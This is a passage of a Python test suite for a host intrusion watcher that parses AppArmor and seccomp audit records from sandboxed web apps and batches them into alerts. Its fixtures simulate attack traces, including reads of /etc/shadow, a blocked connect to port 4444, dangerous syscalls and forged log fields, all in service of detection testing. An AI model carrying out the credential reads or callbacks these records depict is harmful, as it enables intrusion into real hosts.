        self.lab.proc(4999, cgroup="/user.slice/user-0.slice/session-7.scope", exe="/usr/sbin/sshd", ppid=900)
        self.ran(5000, 4999, "/usr/bin/bash", ["-bash"], cgroup="/user.slice/user-0.slice/session-7.scope")
        self.typed(self.PERSON * 2, gap=1)
        self.ticks(15)
        self.shell(200)                                    # alert 1 goes on
        self.ticks(2)
        self.assertEqual(len(self.lab.notices()), 1)

    def test_the_alert_names_the_login_for_a_not_me_button(self):
        """0.9: the alert about a login that looks around carries a hint (act=not_me, user, ses, app: the session and the process that opened it)"""
        self.login()
        self.typed(self.PERSON[:8])
        got = self.lab.notices()
        self.assertEqual([(n["tag"], n.get("act"), n.get("user"), n.get("ses"), n.get("app")) for n in got],
                         [("recon", "not_me", "root", "7", "4999")])
        self.assertEqual(["unit" in got[0], "fp" in got[0]], [False, False])
        # a session of systemd's other kind of number, another account
        self.login("c3", 5100, user="deploy", rhost="")
        self.typed(self.PERSON[:8], n="c3", leader=5100, first=6200)
        got = self.lab.notices()
        self.assertEqual([(n.get("act"), n.get("user"), n.get("ses"), n.get("app")) for n in got], [("not_me", "deploy", "c3", "5100")])
        self.assertEqual(got[0]["text"].split("\n")[0], "The console login of deploy is looking around:")


class FakeKernel:
    """Stands in for the kernel: hands out, round by round, the process messages that wait and
    the opens that are in the fanotify queue at that moment. It writes down in which order it
    was asked."""
    marks, failed = 3, []

    def __init__(self, rounds):
        self.rounds = [list(r) for r in rounds]
        self.now = ([], [])
        self.asked = []

    def read_proc(self):
        self.now = self.rounds.pop(0) if self.rounds else ([], [])
        self.asked.append("proc")
        return self.now[0]

    def read_fan(self):
        self.asked.append("fan")
        return self.now[1]

    def mark_mounts(self):
        self.asked.append("mounts")


# ------------------------------------------------------------------ the audit messages (cages)
SHOP = "auto-sec-cage-shop"


def audit_dg(kind, text, sender=0):
    """One datagram of the audit messages as the kernel sends it to its readers: struct nlmsghdr
    (16 bytes; its type is the record's type), the text, a NUL. With the sender's address, as
    recvfrom() hands it over."""
    body = text.encode("latin-1") + b"\0"
    return struct.pack("=IHHII", 16 + len(body), kind, 0, 0, 0) + body, (sender, 1)


def aa(verdict="ALLOWED", op="exec", name="/usr/bin/dash", profile=SHOP, cls="file", mask="x", raw_name=None, more=""):
    """An AppArmor record (type 1400) as the kernel writes it."""
    return audit_dg(mod.AUDIT_AVC, 'audit(1796418051.083:344): apparmor="%s" operation="%s" class="%s" profile="%s" name=%s '
                    'pid=4730 comm="node" requested_mask="%s" denied_mask="%s" fsuid=999 ouid=0%s'
                    % (verdict, op, cls, profile, raw_name or '"%s"' % name, mask, mask, more))


def sc(number, code="0x50000", subj=SHOP, arch="c000003e"):
    """A system call that systemd refused (type 1326, SECCOMP) as the kernel writes it."""
    return audit_dg(mod.AUDIT_SECCOMP, "audit(1796522954.506:270): auid=4294967295 uid=999 gid=986 ses=4294967295 subj=%s "
                    'pid=3071 comm="node" exe="/usr/bin/node" sig=0 arch=%s syscall=%d compat=0 ip=0x7f47e6f274ed code=%s'
                    % (subj, arch, number, code))


def hexed(text):
    return text.encode().hex().upper()


def parsed(item):
    """A datagram through the real parser, as Kernel.read_audit takes it."""
    rec = mod.audit_record(item[0])
    return mod.cage_event(*rec) if rec else None


class AuditSock:
    """Stands in for the audit socket: hands out its items, then "nothing waits"."""

    def __init__(self, items=()):
        self.items = list(items)
        self.closed = False

    def recvfrom(self, _size):
        if not self.items:
            raise BlockingIOError()
        item = self.items.pop(0)
        if isinstance(item, Exception):
            raise item
        return item

    def close(self):
        self.closed = True


class AuditKernel(FakeKernel):
    """The stand-in kernel, with the audit source read by the real Kernel.read_audit."""
    read_audit = mod.Kernel.read_audit
    close_audit = mod.Kernel.close_audit

    def __init__(self):
        FakeKernel.__init__(self, [])
        self.audit, self.audit_why = AuditSock(), ""


REFUSED_TAIL = ("Your app tried what its cage does not allow. If the app does not do this in its normal work, somebody may be "
                "trying a hole in it.")
ALLOWED_TAIL = "If this is the app's normal work, its list needs this. If not, somebody may be using a hole in the app."


class TestAudit(unittest.TestCase):
    """The records of the audit messages, through the real parser: which count, and what they say."""

    def test_the_real_records(self):
        """the records as the kernel wrote them in the lab: AppArmor's (ALLOWED, DENIED, a name in hex, a root right) and a refused system call"""
        recs = [
            ('audit(1796417869.736:137): apparmor="ALLOWED" operation="mkdir" class="file" profile="auto-sec-cage-shop" '
             'name="/srv/shop/.next/server/x/" pid=2973 comm="libuv-worker" requested_mask="c" denied_mask="c" fsuid=999 ouid=999',
             ("cage", "shop", "allowed", "write: /srv/shop/.next/server/x/")),
            ('audit(1796417877.397:255): apparmor="DENIED" operation="open" class="file" profile="auto-sec-cage-shop" '
             'name="/srv/shop/pages/time.html" pid=2973 comm="libuv-worker" requested_mask="wc" denied_mask="wc" fsuid=999 ouid=999',
             ("cage", "shop", "refused", "write: /srv/shop/pages/time.html")),
            ('audit(1796418051.083:344): apparmor="ALLOWED" operation="exec" class="file" profile="auto-sec-cage-shop" '
             'name="/usr/bin/dash" pid=4730 comm=6E6578742D73657276657220287631 requested_mask="x" denied_mask="x" fsuid=999 '
             'ouid=0 target="auto-sec-cage-shop//null-/usr/bin/dash"',
             ("cage", "shop", "allowed", "start a program: /usr/bin/dash")),
            ('audit(1796418051.090:345): apparmor="ALLOWED" operation="capable" class="cap" profile="auto-sec-cage-shop" pid=4731 '
             'comm="python3" capability=23  capname="sys_nice"',
             ("cage", "shop", "allowed", "use a root right: sys_nice"))]
        for text, want in recs:
            self.assertEqual(parsed(audit_dg(1400, text)), want, text)
        self.assertEqual(parsed(audit_dg(1326, "audit(1796522954.506:270): auid=4294967295 uid=999 gid=986 ses=4294967295 "
                                               "subj=auto-sec-cage-shop pid=3071 comm=\"node\" exe=\"/usr/bin/node\" sig=0 "
                                               "arch=c000003e syscall=165 compat=0 ip=0x7f47e6f274ed code=0x50000")),
                         ("cage", "shop", "refused", "system call mount"))
        # the program's own name in hex: decoded, and cut to printable characters
        self.assertEqual(mod.audit_fields('comm=6E6578742D73657276657220287631 name="x"'), {"comm": "next-server (v1", "name": "x"})
        self.assertEqual(parsed(aa(raw_name=hexed("/srv/shop/a b\x1b[2J\"x"))), ("cage", "shop", "allowed", "start a program: /srv/shop/a b?[2J\"x"))
        # an exec that says "no new privs": the same start
        self.assertEqual(parsed(aa("DENIED", more=' info="no new privs" error=-1')), ("cage", "shop", "refused", "start a program: /usr/bin/dash"))

    def test_child_profiles_and_labels(self):
        """what a started program does is reported under a child profile: it counts for the app; subj= with and without its second word"""
        for profile in (SHOP + "//null-/usr/bin/dash", SHOP + "//null-/usr/bin/dash//null-/usr/bin/id"):
            self.assertEqual(parsed(aa(name="/usr/bin/id", profile=profile)), ("cage", "shop", "allowed", "start a program: /usr/bin/id"))
        for subj in (SHOP, SHOP + " (complain)", SHOP + "//null-/usr/bin/dash (complain)", SHOP + "//null-/srv/shop/a b (complain)"):
            self.assertEqual(parsed(sc(101, subj=subj)), ("cage", "shop", "refused", "system call ptrace"), subj)
        # A started program has no list of its own in try-out mode, so every library it opens is
        # reported. What it only reads is counted; what it writes, starts or asks of root is told.
        child = SHOP + "//null-/usr/bin/dash"
        for op, name, mask in (("open", "/etc/ld.so.cache", "r"), ("file_mmap", "/usr/lib/x86_64-linux-gnu/libc.so.6", "rm"),
                               ("getattr", "/usr/bin/id", "r"), ("open", "/srv/shop/.env.local", "r")):
            self.assertEqual(parsed(aa(op=op, name=name, mask=mask, profile=child)), ("cage_quiet", "shop"), name)
            self.assertEqual(parsed(aa(op=op, name=name, mask=mask, cls="", profile=child + "//null-/usr/bin/id")), ("cage_quiet", "shop"))
        self.assertEqual(parsed(aa(op="open", name="/tmp/x", mask="wc", profile=child)), ("cage", "shop", "allowed", "write: /tmp/x"))
        self.assertEqual(parsed(aa(op="unlink", name="/tmp/x", mask="d", profile=child)), ("cage", "shop", "allowed", "write: /tmp/x"))
        self.assertEqual(parsed(aa(op="capable", cls="cap", profile=child, more=' capname="sys_admin"'))[3], "use a root right: sys_admin")
        # the app itself: what it reads outside its list is told (its list lets it read everything, so this is rare)
        self.assertEqual(parsed(aa(op="file_mmap", name="/srv/shop/x.node", mask="m")), ("cage", "shop", "allowed", "file_mmap: /srv/shop/x.node"))
        self.assertEqual(parsed(aa(op="open", name="/etc/shadow", mask="r")), ("cage", "shop", "allowed", "read: /etc/shadow"))
        # the name of an app: as role 12 allows it, and nothing else
        self.assertEqual(parsed(aa(profile="auto-sec-cage-my-shop2"))[1], "my-shop2")
        self.assertEqual(parsed(aa(profile="auto-sec-cage-" + "a" * 20))[1], "a" * 20)
        for profile in ("unconfined", "auto-sec-cage-", "auto-sec-cage-Shop", "auto-sec-cage-" + "a" * 21, "auto-sec-cage-1shop",
                        "xauto-sec-cage-shop", "auto-sec-cage-shop.x", "auto-sec-cage-shop_x", "/usr/bin/node", "nginx//auto-sec-cage-shop",
                        "auto-sec-cage-shop " + SHOP):
            self.assertIsNone(parsed(aa(profile=profile)), profile)
            self.assertIsNone(parsed(sc(165, subj=profile.replace(" ", "_"))), profile)
        self.assertIsNone(parsed(aa(raw_name="x", profile=hexed("auto-sec-cage-shop x"))))

    def test_a_record_cannot_be_forged(self):
        """the first field of a name wins, read from left to right; a name that holds a field (the kernel writes it in hex) stays a name"""
        forged = '/srv/shop/x" profile="auto-sec-cage-shop" apparmor="DENIED'
        self.assertIsNone(parsed(aa(profile="other-app", raw_name=hexed(forged))))
        self.assertEqual(parsed(aa(raw_name=hexed(forged))), ("cage", "shop", "allowed", "start a program: " + forged))
        # a record whose first profile is another one, and a second one later: the first counts
        self.assertIsNone(parsed(aa(profile="other-app", more=' profile="auto-sec-cage-shop"')))
        self.assertEqual(parsed(aa("ALLOWED", more=' apparmor="DENIED"'))[2], "allowed")
        # the line is never searched for profile=: a word that is no field is skipped
        self.assertIsNone(parsed(audit_dg(1400, 'audit(1.000:1): apparmor="DENIED" operation="exec" class="file" profile="other" '
                                                'name="x profile=auto-sec-cage-shop"')))
        self.assertEqual(mod.audit_fields('a="b c" d=e x=y"z f="g h=i'), {"a": "b c", "d": "e", "h": "i"})
        # a refused call: the end of the line is read. A child profile's name that holds fields cannot forge them.
        subj = SHOP + '//null-/srv/shop/x syscall=1 code=0x7ffc0000 arch=c000003e (complain)'
        self.assertEqual(parsed(sc(165, subj=subj)), ("cage", "shop", "refused", "system call mount"))
        self.assertEqual(parsed(sc(165, subj=subj, code="0x7ffc0000")), None)

    def test_which_records_count(self):
        """only ALLOWED and DENIED of AppArmor, only refused calls of seccomp, only the two types; odd datagrams are no records"""
        for verdict in ("STATUS", "AUDIT", "HINT", "KILL", "allowed", ""):
            self.assertIsNone(parsed(aa(verdict)), verdict)
        self.assertIsNone(parsed(audit_dg(1400, 'audit(1796418051.083:344): apparmor="STATUS" operation="profile_replace" '
                                                'profile="unconfined" name="auto-sec-cage-shop" pid=1 comm="apparmor_parser"')))
        self.assertIsNone(parsed(audit_dg(1300, sc(165)[0][16:-1].decode())))               # the type decides
        self.assertIsNone(parsed(audit_dg(1400, sc(165)[0][16:-1].decode())))
        self.assertIsNone(parsed(audit_dg(1326, aa()[0][16:-1].decode())))
        self.assertIsNone(parsed(audit_dg(1400, 'apparmor="DENIED" operation="exec" profile="auto-sec-cage-shop" name="/x"')))
        self.assertIsNone(parsed(audit_dg(1400, 'audit(1796418051.083:344): apparmor="DENIED" profile="auto-sec-cage-shop" name="/x"')))
        for data in (b"", b"x" * 16, struct.pack("=IHHII", 16, 1400, 0, 0, 0), b"\x00" * 20000):
            self.assertIsNone(mod.audit_record(data))
        # what follows the NUL is not read
        data = aa()[0] + b'junk apparmor="DENIED"'
        self.assertEqual(mod.cage_event(*mod.audit_record(data))[2], "allowed")

    def test_system_calls(self):
        """by name on both architectures, an unknown number as a number, the code decides; clone3 refused with an error is only counted"""
        self.assertEqual(parsed(sc(165))[3], "system call mount")
        self.assertEqual(parsed(sc(40, arch="c00000b7"))[3], "system call mount")
        for x86, arm, name in ((101, 117, "ptrace"), (321, 280, "bpf"), (272, 97, "unshare"), (90, None, "chmod"), (268, 53, "fchmodat"),
                               (452, 452, "fchmodat2"), (175, 105, "init_module"), (169, 142, "reboot"), (155, 41, "pivot_root"),
                               (161, 51, "chroot"), (250, 219, "keyctl"), (298, 241, "perf_event_open"), (323, 282, "userfaultfd"),
                               (310, 270, "process_vm_readv"), (135, 92, "personality"), (227, 112, "clock_settime"),
                               (172, None, "iopl"), (133, None, "mknod"), (259, 33, "mknodat"), (304, 265, "open_by_handle_at"),
                               (163, 89, "acct"), (103, 116, "syslog"), (246, 104, "kexec_load"), (308, 268, "setns")):
            self.assertEqual(parsed(sc(x86))[3], "system call " + name, x86)
            if arm is not None:
                self.assertEqual(parsed(sc(arm, arch="c00000b7"))[3], "system call " + name, arm)
        for number, arch in ((999, "c000003e"), (340, "c000003e"), (250, "c00000b7"), (165, "40000003")):
            self.assertEqual(parsed(sc(number, arch=arch))[3], "system call number %d" % number)
        self.assertEqual(len(mod.SYSCALLS[0xc000003e]), 462)
        self.assertEqual(len(mod.SYSCALLS[0xc00000b7]), 462)
        # the code: refused with an error, or the program was ended; only written down or let through: nothing
        for code in ("0x80000000", "0x0", "0x30000"):
            self.assertEqual(parsed(sc(165, code=code))[3], "system call mount (the program was ended or interrupted)", code)
        for code in ("0x7ffc0000", "0x7fff0000"):
            self.assertIsNone(parsed(sc(165, code=code)))
        # node's one call at every start: counted, not told; on both architectures, also from a child
        for arch in ("c000003e", "c00000b7"):
            self.assertEqual(parsed(sc(435, arch=arch)), ("cage_quiet", "shop"))
        self.assertEqual(parsed(sc(435, subj=SHOP + " (complain)")), ("cage_quiet", "shop"))
        self.assertEqual(parsed(sc(435, code="0x80000000"))[3], "system call clone3 (the program was ended or interrupted)")
        self.assertEqual(parsed(sc(435, arch="40000003"))[3], "system call number 435")

    def test_kinds_in_plain_words(self):
        """a start, a write (by its mask or its operation), a read, a root right, the network, a signal and the rest"""
        want = [(aa(op="open", name="/etc/passwd", mask="r"), "read: /etc/passwd"),
                (aa(op="open", name="/srv/shop/x", mask="rw"), "write: /srv/shop/x"),
                (aa(op="unlink", name="/srv/shop/y", mask="d"), "write: /srv/shop/y"),
                (aa(op="chmod", name="/srv/shop/z", mask=""), "write: /srv/shop/z"),
                (aa(op="file_mmap", name="/srv/shop/lib.so", mask="m"), "file_mmap: /srv/shop/lib.so"),
                (aa(op="capable", cls="cap", raw_name='"x" capability=21', more=' capname="sys_admin"'), "use a root right: sys_admin"),
                (audit_dg(1400, 'audit(1.000:1): apparmor="DENIED" operation="capable" class="cap" profile="auto-sec-cage-shop" '
                                'pid=1 comm="node" capability=12'), "use a root right: capability 12"),
                (audit_dg(1400, 'audit(1.000:1): apparmor="DENIED" operation="connect" class="net" profile="auto-sec-cage-shop" '
                                'pid=1 comm="node" family="inet" sock_type="stream" protocol=6 requested="connect" denied="connect" '
                                'faddr=203.0.113.9 fport=4444'), "network: connect inet stream to 203.0.113.9 port 4444"),
                (audit_dg(1400, 'audit(1.000:1): apparmor="DENIED" operation="create" class="net" profile="auto-sec-cage-shop" '
                                'pid=1 comm="node" family="packet" sock_type="raw" protocol=768'), "network: create packet raw"),
                (audit_dg(1400, 'audit(1.000:1): apparmor="DENIED" operation="signal" class="signal" profile="auto-sec-cage-shop" '
                                'pid=1 comm="node" requested_mask="send" denied_mask="send" signal=kill peer="unconfined"'),
                 "signal: unconfined"),
                (audit_dg(1400, 'audit(1.000:1): apparmor="DENIED" operation="ptrace" class="ptrace" profile="auto-sec-cage-shop" '
                                'pid=1 comm="node" requested_mask="read" denied_mask="read" peer="unconfined"'), "ptrace: unconfined"),
                (audit_dg(1400, 'audit(1.000:1): apparmor="DENIED" operation="mount" class="mount" info="failed flags match" '
                                'error=-13 profile="auto-sec-cage-shop" name="/mnt/" pid=1 comm="node" fstype="tmpfs"'), "mount: /mnt/"),
                (audit_dg(1400, 'audit(1.000:1): apparmor="DENIED" operation="userns_create" class="namespace" '
                                'profile="auto-sec-cage-shop" pid=1 comm="node" requested="userns_create" denied="userns_create"'),
                 "userns_create")]
        for item, what in want:
            self.assertEqual(parsed(item)[3], what)
        # every value is cut: a long name, and a line in the message stays short
        self.assertEqual(len(parsed(aa(name="/srv/" + "x" * 500))[3]), len("start a program: ") + 100)


class TestCage(WithWatcher):
    """What the watcher makes of a cage's records: one message, then the rhythm, the bounds, the log, status and the command."""

    def setUp(self):
        super().setUp()
        self.k = AuditKernel()
        self.base = self.lab.clock.t

    def say(self, *items):
        """Datagrams the kernel sends now: one round of the watcher reads them."""
        self.k.audit.items += list(items)
        self.w.turn(self.k)

    def at(self, seconds):
        """The clock at base + seconds, and the work by the clock."""
        self.lab.clock.t = self.base + seconds
        self.w.tick(self.k)

    def cages(self):
        got = self.lab.notices()
        self.assertTrue(all(n["tag"] == "cage" for n in got), [n["tag"] for n in got])
        return got

    def test_one_message_with_counts(self):
        """four records, two verdicts: one message after 20 quiet seconds, with a part for each verdict, counts, the time, no button"""
        self.at(1)
        self.say(aa(), sc(90), aa(name="/usr/bin/id"))
        self.at(10)
        self.say(aa(), aa(op="open", name="/etc/passwd", mask="r"))
        self.at(29)
        self.assertEqual(self.cages(), [])
        self.at(30)
        (n,) = self.cages()
        self.assertEqual(n["text"].split("\n"), [
            "The cage of the web app shop refused:",
            "- system call chmod (1 time)",
            "1 time in all.",
            "The cage of the web app shop would have refused (try-out mode: nothing was stopped):",
            "- start a program: /usr/bin/dash (2 times)",
            "- start a program: /usr/bin/id (1 time)",
            "- read: /etc/passwd (1 time)",
            "4 times in all.",
            "time: " + mod.both_times(self.base + 1),
            REFUSED_TAIL, ALLOWED_TAIL])
        self.assertEqual(n["short"], time.strftime("%H:%M UTC", time.gmtime(self.base + 1))
                         + " cage shop: refused 1 time, would have refused 4 times (chmod, dash, id, ...)")
        self.assertFalse(any(k in n for k in ("act", "unit", "user", "fp", "ses", "app")))       # no button
        self.assertIsNone(detect.hint_of("cage", "stop_unit", "auto-sec-cage-shop.service"))
        st = self.w.status(self.k)
        self.assertEqual((st["cage"], st["counts"]["cage_events"], st["counts"]["cage_said"]), ("on", 5, 1))
        # it goes out during the learning time, and is an alert for status's "last alert"
        self.assertEqual((st["mode"], st["last_alert"]), ("learning", self.base + 30))

    def test_at_the_latest_a_minute(self):
        """events every 10 seconds: the first message goes out 60 s after the first one"""
        for s in range(1, 61, 10):
            self.at(s)
            self.say(aa("DENIED"))
            self.assertEqual(self.cages(), [])
        self.at(61)
        (n,) = self.cages()
        self.assertIn("- start a program: /usr/bin/dash (6 times)", n["text"])

    def test_the_rhythm_after_a_message(self):
        """after a message: the next one 10 minutes later, then at most one an hour, each with the count since the message before; an hour of quiet starts anew"""
        self.at(1)
        self.say(aa("DENIED"))
        self.at(21)
        self.assertEqual(len(self.cages()), 1)
        said = self.base + 21
        for s in range(30, 600, 30):
            self.at(s)
            self.say(aa("DENIED"))
        self.at(620)
        self.assertEqual(self.cages(), [])
        self.at(621)
        (n,) = self.cages()
        lines = n["text"].split("\n")
        self.assertEqual(lines[:4], ["It goes on: 19 more since the message of %s." % time.strftime("%H:%M UTC", time.gmtime(said)),
                                     "The cage of the web app shop refused:", "- start a program: /usr/bin/dash (19 times)",
                                     "19 times in all."])
        self.assertEqual(lines[4], "time: " + mod.both_times(self.base + 30))
        # then at most one an hour
        self.at(700)
        self.say(aa("DENIED"), aa("DENIED"))
        self.at(1400)
        self.say(aa("DENIED"))
        self.at(621 + 3599)
        self.assertEqual(self.cages(), [])
        self.at(621 + 3600)
        (n,) = self.cages()
        self.assertTrue(n["text"].startswith("It goes on: 3 more since the message of "), n["text"])
        # nothing for an hour after a message: what comes then is a new story (the first message's rule)
        self.at(4221 + 3600)
        self.say(aa("DENIED"))
        self.at(4221 + 3620)
        (n,) = self.cages()
        self.assertTrue(n["text"].startswith("The cage of the web app shop refused:\n"), n["text"])
        self.assertEqual(self.w.cage.count["said"], 4)

    def test_a_follow_up_waits_for_the_burst_to_end(self):
        """a message whose wait is over still goes out only when its app was quiet for 20 s: never in the middle of a burst"""
        self.at(1)
        self.say(aa("DENIED"))
        self.at(21)
        self.assertEqual(len(self.cages()), 1)
        # 20 minutes later (the 10 minutes are long over): 30 records in 10 seconds
        for s in range(1200, 1210):
            self.at(s)
            self.say(aa("DENIED"), aa("DENIED"), aa("DENIED"))
            self.assertEqual(self.cages(), [])
        self.at(1228)
        self.assertEqual(self.cages(), [])
        self.at(1229)
        (n,) = self.cages()
        self.assertIn("It goes on: 30 more since the message of ", n["text"])
        self.assertIn("- start a program: /usr/bin/dash (30 times)", n["text"])
        # records that never pause: 60 s after the first one
        for s in range(5000, 5070):
            self.at(s)
            self.say(aa("DENIED"))
            if s < 5060:
                self.assertEqual(self.cages(), [], s)
        (n,) = self.cages()
        self.assertIn("- start a program: /usr/bin/dash (6", n["text"])

    def test_a_new_kind_is_told_sooner_three_times_an_hour(self):
        """a kind not told in 24 hours breaks the wait (the 20 s rule), at most 3 times an hour per app; past that it waits like the rest"""
        self.at(1)
        self.say(aa("DENIED"))
        self.at(21)
        self.assertEqual(len(self.cages()), 1)
        for n, s in enumerate((100, 200, 300)):
            self.at(s)
            self.say(sc(165 + n))                          # mount, umount2, swapon: new kinds
            self.at(s + 19)
            self.assertEqual(self.cages(), [])
            self.at(s + 20)
            (msg,) = self.cages()
            self.assertIn("- system call %s (1 time)" % ("mount", "umount2", "swapon")[n], msg["text"])
        self.at(400)
        self.say(sc(168))                                  # swapoff: a fourth new kind within the hour
        self.at(420)
        self.at(3000)
        self.assertEqual(self.cages(), [])
        self.at(320 + 3600)                                # the hour after the last message
        (msg,) = self.cages()
        self.assertIn("- system call swapoff (1 time)", msg["text"])
        # a kind that was told is no new kind for 24 hours: it waits for the rhythm
        self.at(4000)
        self.say(sc(165))
        self.at(4100)
        self.assertEqual(self.cages(), [])
        # a kind of another verdict is a kind of its own
        self.say(aa("ALLOWED"))
        self.at(4120)
        (msg,) = self.cages()
        self.assertIn("would have refused (try-out mode: nothing was stopped):\n- start a program: /usr/bin/dash (1 time)", msg["text"])
        self.assertIn("- system call mount (1 time)", msg["text"])

    def test_many_apps_and_the_bounds(self):
        """20 apps are kept, each with messages of its own; 40 kinds in a collection, 8 lines in a part, 100 kinds in the log"""
        self.at(1)
        self.say(*[aa(profile="auto-sec-cage-app%02d" % n) for n in range(25)])
        self.at(21)
        got = self.cages()
        self.assertEqual(len(got), 20)
        self.assertEqual(sorted(n["text"].split("\n")[0] for n in got)[:2],
                         ["The cage of the web app app00 would have refused (try-out mode: nothing was stopped):",
                          "The cage of the web app app01 would have refused (try-out mode: nothing was stopped):"])
        self.at(30)
        self.say(*[aa(profile="auto-sec-cage-app%02d" % n) for n in range(20, 25)])       # now there is room: the longest quiet make it
        self.at(50)
        self.assertEqual(len(self.cages()), 5)
        self.assertEqual(len(self.w.cage.apps), 20)
        # one app, 50 kinds at once
        self.at(5000)
        self.say(aa("DENIED"))
        self.say(*[aa("DENIED", op="open", name="/srv/shop/f%02d" % n, mask="w") for n in range(50)])
        self.at(5020)
        (n,) = [x for x in self.cages() if "web app shop" in x["text"]]
        lines = n["text"].split("\n")
        self.assertEqual(lines[:2], ["The cage of the web app shop refused:", "- start a program: /usr/bin/dash (1 time)"])
        self.assertEqual(lines[2:9], ["- write: /srv/shop/f%02d (1 time)" % i for i in range(7)])
        self.assertEqual(lines[9:12], ["... and 32 more kinds (32 times)", "40 times in all.",
                                       "... and 11 more kinds (11 times) that this message has no room for"])
        self.assertLessEqual(len(n["text"]), 3000)
        # the log keeps 100 kinds of an app: the oldest make room
        self.at(6000)
        self.say(*[aa("DENIED", op="open", name="/srv/shop/g%03d" % n, mask="w") for n in range(80)])
        kinds = self.w.cage.apps["shop"]["kinds"]
        self.assertEqual(len(kinds), 100)
        self.assertNotIn(("refused", "start a program: /usr/bin/dash"), kinds)
        self.assertIn(("refused", "write: /srv/shop/g079"), kinds)
        # long values: every line of a message stays inside the sender's limits
        self.w.stop(self.k)
        self.assertEqual(len(self.cages()), 1)             # the stop tells what still waited
        self.at(9000)
        self.say(*[aa("DENIED", name="/srv/" + "%02d" % n + "x" * 400) for n in range(8)]
                 + [aa("ALLOWED", name="/srv/" + "%02d" % n + "y" * 400) for n in range(8)])
        self.at(9020)
        (n,) = self.cages()
        self.assertLessEqual(len(n["text"]), 3000)
        self.assertTrue(n["text"].endswith(ALLOWED_TAIL), n["text"][-200:])

    def test_a_stop_and_a_kill(self):
        """a stop sends what waits; after a kill the next watcher sends it from cage.json, and knows what was told"""
        self.at(1)
        self.say(aa("DENIED"))
        self.w.stop(self.k)
        (n,) = self.cages()
        self.assertIn("- start a program: /usr/bin/dash (1 time)", n["text"])
        self.assertEqual(json.loads(self.lab.read("/var/lib/auto-sec/breakin/cage.json"))["apps"]["shop"]["wait"], None)
        self.restart(stop=False)
        self.at(100)
        self.say(aa("DENIED"), sc(165))
        self.at(102)                                       # (cage.json is written within the work by the clock)
        self.restart(stop=False)                           # killed: nothing was sent
        self.assertEqual(self.cages(), [])
        self.at(105)
        self.assertEqual(self.cages(), [])
        self.at(120)                                       # 20 s after the last event (the mount is new): from the file
        (n,) = self.cages()
        self.assertTrue(n["text"].startswith("It goes on: 2 more since the message of "), n["text"])
        self.assertIn("- system call mount (1 time)", n["text"])
        self.assertEqual(self.w.cage.count["said"], 1)

    def test_lost_reports_and_the_quiet_call(self):
        """the kernel dropped reports: counted, and said in the next message; node's clone3 at a start: counted, never told"""
        self.at(1)
        self.say(sc(435), sc(435, subj=SHOP + " (complain)"))
        self.at(100)
        self.assertEqual(self.cages(), [])
        self.k.audit.items = [OSError(errno.ENOBUFS, "x")]
        self.w.turn(self.k)
        self.at(200)
        self.assertEqual(self.cages(), [])
        self.say(aa(profile="auto-sec-cage-twin"))
        self.at(220)
        (n,) = self.cages()
        self.assertIn("The kernel dropped some of its reports (1 time) because they came too fast: there may have been more.",
                      n["text"])
        c = self.w.status(self.k)["counts"]
        self.assertEqual((c["cage_events"], c["cage_quiet"], c["cage_lost"], c["cage_said"]), (3, 2, 1, 1))
        self.assertNotIn("shop", self.w.cage.apps)

    def test_a_record_that_is_not_the_kernels_and_an_odd_event(self):
        """a datagram from another sender is not read; the watcher never stops for an event it cannot use"""
        self.at(1)
        self.say(audit_dg(mod.AUDIT_AVC, 'audit(1.000:1): apparmor="DENIED" operation="exec" class="file" '
                          'profile="auto-sec-cage-shop" name="/usr/bin/dash"', sender=4242))
        self.at(30)
        self.assertEqual((self.cages(), self.w.cage.count["events"]), ([], 0))
        self.w.feed_cage(("cage", "shop"))
        self.assertEqual(self.w.count["errors"], 1)
        self.w.count["errors"] = 0                         # (counted on purpose in this test)

    def test_the_log_and_the_command(self):
        """cage.json is bounded and cleaned; `cage` and `cage --json` show it; a damaged file starts empty; status has one line"""
        self.at(1)
        self.say(aa("DENIED"), aa("DENIED"), sc(165), aa(profile="auto-sec-cage-twin", op="open", name="/etc/hostname", mask="r"))
        self.at(21)
        self.cages()
        self.w.stop(self.k)
        r = subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "cage", "--json"], capture_output=True,
                           text=True, timeout=60)
        self.assertEqual((r.returncode, r.stderr), (0, ""))
        out = json.loads(r.stdout)
        self.assertEqual(out["lost"], 0)
        self.assertEqual([a["app"] for a in out["apps"]], ["shop", "twin"])
        self.assertEqual(sorted((k["verdict"], k["what"], k["count"]) for k in out["apps"][0]["kinds"]),
                         [("refused", "start a program: /usr/bin/dash", 2), ("refused", "system call mount", 1)])
        self.assertEqual(out["apps"][1]["kinds"], [{"verdict": "let through", "what": "read: /etc/hostname", "count": 1,
                                                    "first": int(self.base + 1), "last": int(self.base + 1)}])
        r = subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "cage"], capture_output=True, text=True, timeout=60)
        self.assertEqual(r.returncode, 0)
        self.assertIn("the web app shop: 3 times in all\n  refused          2  start a program: /usr/bin/dash  (first ", r.stdout)
        self.assertIn("the web app twin: 1 time in all\n  let through      1  read: /etc/hostname", r.stdout)
        # hostile and damaged files: no error, cleaned, inside the limits
        hostile = {"lost": "x", "apps": {"shop": {"kinds": [{"verdict": "refused", "what": "a{{ x }}\x1b" + "y" * 400, "n": 3}] * 3
                                                  + [{"verdict": "maybe", "what": "z", "n": 1}, "junk"]
                                                  + [{"verdict": "allowed", "what": "w%d" % n, "n": -5} for n in range(200)],
                                                  "wait": {"items": [["refused", "q", "x"], ["x"]] * 50, "first": "y"}, "news": "x"},
                                         "Bad Name": {"kinds": []}, "x" * 30: {}, "twin": "junk"}}
        self.lab.write("/var/lib/auto-sec/breakin/cage.json", json.dumps(hostile))
        r = subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "cage", "--json"], capture_output=True,
                           text=True, timeout=60)
        self.assertEqual((r.returncode, r.stderr), (0, ""))
        out = json.loads(r.stdout)
        self.assertEqual([a["app"] for a in out["apps"]], ["shop"])
        self.assertEqual(len(out["apps"][0]["kinds"]), 100)
        self.assertNotIn("{", r.stdout.replace('{"', "").replace("[{", "").replace(", {", ""))
        cage = mod.Cage({}, None)
        self.assertEqual(cage.apps["shop"]["wait"]["items"], {("refused", "q"): 1})
        for body in ("", "{", "[]", "null", '{"apps": []}', '{"apps": {"shop": []}}', "\x00\xff"):
            self.lab.write("/var/lib/auto-sec/breakin/cage.json", body.encode("latin-1"))
            r = subprocess.run([sys.executable, "-I", PROGRAM, "--root", self.lab.root, "cage"], capture_output=True, text=True,
                               timeout=60)
            self.assertEqual((r.returncode, r.stdout, r.stderr),
                             (0, "no cage has reported anything (/var/lib/auto-sec/breakin/cage.json is empty or not there)\n", ""))
        # a watcher that starts on a damaged file starts empty, and works
